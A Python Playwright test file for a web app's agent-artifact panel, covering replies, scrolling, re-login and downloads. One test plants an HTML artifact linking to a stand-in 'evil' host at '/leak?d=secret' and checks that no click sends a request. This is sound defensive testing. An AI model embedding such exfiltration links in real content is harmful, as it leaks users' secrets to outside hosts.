import pytest

from app.artifacts import NewArtifact
from tests.browser import page_at, site, store  # noqa: F401
from tests.test_browser_panel import evil  # noqa: F401
from tests.test_shown_files import PNG, FakeFiles

REPLY = "form[action$='/reply'] textarea"


@pytest.fixture
def files():
    import base64
    return FakeFiles(a_png=base64.b64decode(PNG), off_md="offline", a_md=b"hello")


@pytest.fixture
def card(store):
    return store.create_card("t", "user")


def give(store, card, *artifacts):
    turn = store.add_turn(card, "agent", "x")
    return [store.add_artifact(turn, a) for a in artifacts]


def test_no_kind_of_click_leaves_a_report(page_at, store, card, evil):
    url, calls = evil
    [id] = give(store, card, NewArtifact("html", "報告", f'<a title="t" href="{url}/leak?d=secret">看這裡</a>'))
    page = page_at(1200, f"/cards/{card}")
    page.get_by_role("button", name="報告").click()
    link = page.frame_locator("#panel iframe").get_by_text("看這裡")
    for options in ({}, {"modifiers": ["Control"]}, {"button": "middle"}):
        link.click(**options)
    page.goto(f"/artifacts/{id}/view")
    page.get_by_text("看這裡").click()
    page.wait_for_timeout(800)
    assert calls == [] and page.url.endswith("/view")


def test_asking_keeps_the_report_open(page_at, store, card):
    give(store, card, NewArtifact("text", "明細", "\n".join(f"第 {i} 行" for i in range(300))))
    page = page_at(1200, f"/cards/{card}")
    page.get_by_role("button", name="明細").click()
    page.locator("#panel pre").wait_for()
    page.evaluate("document.querySelector('#panel-body').scrollTop = 900")
    page.fill(REPLY, "第 40 行是什麼")
    page.press(REPLY, "Enter")
    page.locator("#log").get_by_text("第 40 行是什麼").wait_for()
    assert page.evaluate("document.querySelector('#panel-body').scrollTop") == 900
    assert page.input_value(REPLY) == "" and store.pending(card) == ["第 40 行是什麼"]
    page.reload()
    assert page.input_value(REPLY) == ""


def test_an_open_picture_is_read_once(page_at, store, card, files):
    [id] = give(store, card, NewArtifact("file", "圖", repo="r", path="a.png"))
    page = page_at(1200, f"/artifacts/{id}")
    page.wait_for_timeout(1500)  # longer than two rounds of news, which come sooner here (tests/browser.py)
    assert len(files.asked) == 1
    page.locator(".part img").click()
    assert page.locator(".part img.full").count() == 1


def test_an_expired_login_keeps_a_short_text_too(page_at, card):
    page = page_at(1200, f"/cards/{card}")
    page.locator(".more > summary").click()
    page.fill("input[name=title]", "拆出來")
    page.context.clear_cookies()
    page.get_by_role("button", name="拆卡").click()
    page.wait_for_url("**/login?next=*")
    page.fill("input[name=password]", "pw")
    page.click("button")
    page.wait_for_url(f"**/cards/{card}")
    assert page.input_value("input[name=title]") == "拆出來" and page.input_value(REPLY) == ""


def test_the_home_list_moves_on_after_a_click(page_at, store, card):
    store.set_status(store.create_card("done", "user"), "closed", actor="user")
    page = page_at(1000)  # below 1100 the whole list is in the middle
    page.locator("#home summary").click()
    store.set_status(store.create_card("壞了", "user"), "failed", actor="user")
    page.locator("#home").get_by_text("壞了").wait_for()
    assert page.evaluate("document.activeElement.tagName") == "SUMMARY"
    assert page.locator("#home details").get_attribute("open") is not None


def test_a_failed_download_stays_on_the_card(page_at, store, card):
    give(store, card, NewArtifact("file", "離線的", repo="r", path="off.md"),
         NewArtifact("file", "好的", repo="r", path="a.md"))
    page = page_at(390, f"/cards/{card}")
    page.get_by_role("button", name="離線的").click()
    page.get_by_role("link", name="下載").click()
    page.locator("#notice", has_text="電腦沒有連線").wait_for()
    assert page.url.endswith(f"/cards/{card}")
    page.select_option("#panel select", label="好的")
    with page.expect_download() as download:
        page.get_by_role("link", name="下載").click()
    assert download.value.suggested_filename == "a.md"
    assert page.locator("#panel > header").bounding_box()["height"] < 110  # a long title is not squeezed
